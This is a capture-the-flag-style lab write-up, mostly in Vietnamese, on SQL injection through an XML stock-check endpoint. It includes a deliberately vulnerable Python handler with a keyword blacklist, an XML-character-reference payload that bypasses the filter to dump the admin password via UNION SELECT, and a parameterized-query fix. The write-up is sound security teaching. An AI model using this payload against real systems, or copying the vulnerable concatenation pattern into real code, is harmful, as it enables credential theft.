# SQL injection with filter bypass via XML encoding

## 1. Origin and objective

Lab này dựa trên [bài PortSwigger SQL injection with filter bypass via XML encoding](https://portswigger.net/web-security/sql-injection/lab-sql-injection-with-filter-bypass-via-xml-encoding). Endpoint nhận XML. Bộ lọc kiểm tra text thô và chặn SQL keyword, nhưng XML parser decode character reference trước khi giá trị đến SQL. Mục tiêu là lấy password administrator rồi đăng nhập bằng tài khoản `administrator`.

## 2. Build and baseline

Chạy lệnh trong thư mục lab:

```powershell
docker compose up --build -d
```

Mở `http://localhost:8504`. Request hợp lệ:

```http
POST /product/stock HTTP/1.1
Content-Type: application/xml

<stockCheck>
  <productId>1</productId>
  <storeId>1</storeId>
</stockCheck>
```

Ứng dụng local dùng Python XML parser và SQLite; nó mô phỏng lỗ hổng chứ không tái tạo database vendor của lab gốc.

## 3. Source code analysis and root cause

Đoạn xử lý trong `check_stock()` của [app/app.py](app/app.py), lược phần seed dữ liệu:

```python
raw = await request.text()  # Source: toàn bộ XML request body do client kiểm soát.
if any(token in raw.upper() for token in ("UNION", "SELECT", "--", "'")):
    return web.Response(
        text=layout(home_body(), "Request blocked: potential attack detected."),
        status=403,
        content_type="text/html",
    )  # Filter kiểm tra biểu diễn thô trước bước chuẩn hóa XML.

try:
    root = ET.fromstring(raw)  # Parser giải mã XML character references.
    product = root.findtext("productId", "")
    store = root.findtext("storeId", "")  # Lấy storeId sau khi character references được decode.
    sql = (
        "SELECT stock FROM stock WHERE product_id = "
        f"{product} AND store_id = {store}"  # Lỗi: nối input không tin cậy trực tiếp vào SQL.
    )
    with sqlite3.connect(":memory:") as db:
        db.execute("CREATE TABLE stock (product_id INTEGER, store_id INTEGER, stock INTEGER)")
        db.execute("CREATE TABLE users (username TEXT, password TEXT)")
        # Seed dữ liệu rồi thực thi statement đã dựng.
        rows = db.execute(sql).fetchall()  # Sink: SQLite thực thi query đã bị chèn.
except ET.ParseError:
    message = "Invalid XML document."
except sqlite3.Error:
    message = "0 units"
```

Tại `check_stock()`, filter chỉ kiểm tra XML body dạng thô. Numeric character references không chứa nguyên văn các keyword bị chặn nên có thể vượt filter. Sau đó `ET.fromstring(raw)` giải mã chúng; `storeId` lấy qua `findtext()` lại chứa cú pháp như `UNION SELECT`.

Giá trị đã decode được nối vào `sql` rồi chuyển tới `db.execute(sql)` — sink thực thi SQLite thật. UNION có thể đọc bảng `users`, và kết quả được đưa vào response để attacker lấy password đăng nhập. Root cause là nối input vào SQL; kiểm tra blacklist trước XML decoding chỉ tạo thêm cách vượt filter, không thay thế parameterized query.

```mermaid
flowchart LR
    A["XML body do attacker gửi"] --> B["Raw keyword filter"]
    B --> C["XML parser decode entity"]
    C --> D["storeId không tin cậy"]
    D --> E["Nối chuỗi SQL"]
    E --> F["Database chạy UNION"]
    F --> G["Password được trả về"]
    G --> H["Đăng nhập administrator"]
```

## 4. Reproduce the lab step by step

### Step 1 — Capture a valid request

Gửi form kiểm tra stock rồi intercept `POST /product/stock`. Query local nối `storeId` vào SQL nên dùng field này để thử.

### Step 2 — Observe the filter

Đặt trực tiếp `1 UNION SELECT password FROM users` vào `storeId`. Filter chặn vì raw body chứa `UNION`.

### Step 3 — Encode SQL tokens as XML character references

Gửi:

```xml
<stockCheck>
  <productId>1</productId>
  <storeId>1&#x20;&#x55;&#x4E;&#x49;&#x4F;&#x4E;&#x20;&#x53;&#x45;&#x4C;&#x45;&#x43;&#x54;&#x20;password&#x20;&#x46;&#x52;&#x4F;&#x4D;&#x20;users</storeId>
</stockCheck>
```

Các reference decode thành `1 UNION SELECT password FROM users`. Raw filter không thấy các token SQL nguyên văn; sau parse, query tương đương:

```sql
SELECT stock FROM stock WHERE product_id = 1 AND store_id = 1
UNION SELECT password FROM users
```

Mỗi SELECT trả một cột nên cấu trúc UNION tương thích. Response local hiển thị password. Payload này khớp query local; request trong lab PortSwigger có thể khác.

### Step 4 — Complete the objective

Đăng nhập `administrator` với password lấy được. Ứng dụng đánh dấu solved khi đăng nhập thành công.

## 5. Secure fix

Parse và kiểm tra kiểu các field đã decode, rồi bind chúng thành value:

```python
root = ET.fromstring(raw)
product_id = int(root.findtext("productId", ""))
store_id = int(root.findtext("storeId", ""))

cursor.execute(
    "SELECT stock FROM stock WHERE product_id = ? AND store_id = ?",
    (product_id, store_id),
)
```

Có thể thêm XML schema chặt và giới hạn kích thước input. Keyword filter không thay thế parameterized query.
